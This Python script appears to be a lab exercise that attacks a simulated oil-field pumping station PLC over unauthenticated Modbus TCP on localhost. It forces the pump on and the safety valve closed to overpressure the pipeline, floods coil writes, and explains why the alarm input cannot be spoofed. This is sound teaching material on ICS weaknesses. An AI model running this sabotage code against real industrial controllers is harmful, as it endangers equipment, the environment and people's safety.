"""
attack_sim.py - Sprint 3 Attack Simulation

Independent, standalone Modbus TCP client that acts as a malicious third
party against the oil-field pumping station simulated by plc_server.py.

It connects to the SAME PLC on 127.0.0.1:5020 that hmi_gui.py talks to,
but it is NOT the HMI: nothing here authenticates or identifies itself as
the legitimate operator, because standard Modbus TCP has no concept of
authentication at all. That is exactly the vulnerability this script
demonstrates.

Run this WHILE plc_server.py and hmi_gui.py are both running, so the
attack's effect is visible live on the operator's dashboard, and so the
traffic can be captured at the same time in Wireshark (filter: tcp.port
== 5020 or modbus).

Modbus map (must match plc_server.py):
  Holding Register [0] -> Pipeline Pressure (PSI)
  Holding Register [1] -> Flow Rate (barrels/min)
  Coil [0]             -> Pump (True = ON / False = OFF)
  Coil [1]             -> Safety Valve (True = OPEN / False = CLOSED)
  Discrete Input [0]   -> High-Pressure Alarm (read-only, set by plc_server.py)

Usage:
  python attack_sim.py sabotage   -> Scenario A
  python attack_sim.py flood      -> Scenario B
  python attack_sim.py spoof      -> Scenario C (probes the alarm input)
  python attack_sim.py all        -> runs all three in sequence
"""

import sys
import time
from pymodbus.client import ModbusTcpClient

TARGET_IP = "127.0.0.1"
TARGET_PORT = 5020

REG_PRESSURE = 0
REG_FLOW = 1
COIL_PUMP = 0
COIL_VALVE = 1
DI_ALARM = 0


def connect():
    client = ModbusTcpClient(TARGET_IP, port=TARGET_PORT)
    if not client.connect():
        print(f"[attacker] Could not connect to {TARGET_IP}:{TARGET_PORT}")
        sys.exit(1)
    print(f"[attacker] Connected to target PLC at {TARGET_IP}:{TARGET_PORT}")
    print("[attacker] No credentials were required. No authentication exists in Modbus TCP.\n")
    return client


def read_state(client, label=""):
    hr = client.read_holding_registers(address=0, count=2)
    di = client.read_discrete_inputs(address=0, count=1)
    pressure = hr.registers[0] if not hr.isError() else "ERR"
    flow = hr.registers[1] if not hr.isError() else "ERR"
    alarm = di.bits[0] if not di.isError() else "ERR"
    print(f"[attacker]{label} pressure={pressure} PSI  flow={flow} bbl/min  alarm={alarm}")
    return pressure, flow, alarm


# ---------------------------------------------------------------------
# Scenario A: Unauthorized Process Sabotage
# Forces Pump=ON and Valve=CLOSED repeatedly, regardless of what the
# legitimate operator is doing on hmi_gui.py, driving pressure toward
# (and past) the high-pressure alarm threshold.
# ---------------------------------------------------------------------
def scenario_sabotage(client, duration=45, interval=1.0):
    print("=" * 70)
    print("SCENARIO A: Unauthorized Process Sabotage")
    print("Forcing Pump=ON and Valve=CLOSED every second for "
          f"{duration}s, overriding the operator's own commands.")
    print("=" * 70)

    end_time = time.time() + duration
    while time.time() < end_time:
        client.write_coil(address=COIL_PUMP, value=True)
        client.write_coil(address=COIL_VALVE, value=False)
        read_state(client, " [forcing pump ON, valve CLOSED]")
        time.sleep(interval)

    print("[attacker] Scenario A complete.\n")


# ---------------------------------------------------------------------
# Scenario B: Rapid Write Flood
# Sends coil writes to the pump at high frequency, far faster than any
# human operator could click a button, to demonstrate that the control
# surface has no rate limiting at all.
# ---------------------------------------------------------------------
def scenario_flood(client, total_writes=100):
    print("=" * 70)
    print(f"SCENARIO B: Rapid Write Flood ({total_writes} writes, no delay)")
    print("Toggling the pump coil as fast as the network allows.")
    print("=" * 70)

    start = time.time()
    state = False
    for i in range(total_writes):
        state = not state
        client.write_coil(address=COIL_PUMP, value=state)
    elapsed = time.time() - start

    print(f"[attacker] Sent {total_writes} coil writes in {elapsed:.2f}s "
          f"({total_writes/elapsed:.1f} writes/sec). No rate limiting observed.")
    read_state(client, " [state after flood]")
    print("[attacker] Scenario B complete.\n")


# ---------------------------------------------------------------------
# Scenario C: Alarm Spoofing attempt
# Tries to directly write the high-pressure alarm Discrete Input to
# False, to hide a real alarm from the operator. This is expected to
# fail/be rejected, because Modbus TCP has no standard write function
# for Discrete Inputs (function codes 1/5/15 target Coils only). That
# restriction is itself a finding worth reporting: not every point in
# a SCADA system is writable by an external client, but the ones that
# ARE writable (coils, holding registers) have no protection at all.
# ---------------------------------------------------------------------
def scenario_spoof(client):
    print("=" * 70)
    print("SCENARIO C: Alarm Spoofing attempt (Discrete Input)")
    print("Attempting to force Discrete Input[0] (high-pressure alarm) to False.")
    print("=" * 70)

    before_pressure, before_flow, before_alarm = read_state(client, " [state before attempt]")

    # IMPORTANT: pymodbus's client has no function that targets the Discrete
    # Input table at all. write_coil() (Modbus function code 5) always
    # targets the Coils table, never Discrete Inputs - even if you pass the
    # same address number, because Coils and Discrete Inputs are two
    # separate data tables in the Modbus spec, not two halves of one table.
    # So this is not "trying and getting rejected" - there is no client-side
    # call that could even construct a Discrete Input write request. We
    # deliberately do NOT call write_coil(address=DI_ALARM, ...) here,
    # because on this server DI_ALARM (0) is the same address number as
    # COIL_PUMP (0), and calling write_coil would silently toggle the pump
    # instead of touching the alarm - a misleading "false success" that is
    # worth knowing about but not worth reproducing in the demo.
    print("[attacker] No write function exists for Discrete Inputs in the Modbus "
          "client API (function codes 5/15 target Coils, 6/16 target Holding "
          "Registers only). There is no request this script can send that would "
          "even attempt to alter Discrete Input[0] - the protocol itself makes "
          "this point unreachable for writes, by design.")

    after_pressure, after_flow, after_alarm = read_state(client, " [state after attempt, unchanged]")
    print("[attacker] Finding: process inputs reported through Discrete Inputs "
          "(like this alarm) cannot be spoofed directly over standard Modbus TCP. "
          "The real exposure is the writable Coils (pump, valve) and Holding "
          "Registers, demonstrated in Scenarios A and B - an attacker who wants "
          "to hide this alarm would have to manipulate the underlying pressure "
          "process itself (e.g. via the pump/valve coils), not the alarm bit "
          "directly.\n")


if __name__ == "__main__":
    scenario = sys.argv[1] if len(sys.argv) > 1 else "all"
    client = connect()

    try:
        if scenario in ("sabotage", "all"):
            scenario_sabotage(client)
        if scenario in ("flood", "all"):
            scenario_flood(client)
        if scenario in ("spoof", "all"):
            scenario_spoof(client)
        if scenario not in ("sabotage", "flood", "spoof", "all"):
            print(f"Unknown scenario '{scenario}'. Use: sabotage | flood | spoof | all")
    finally:
        client.close()
        print("[attacker] Disconnected.")
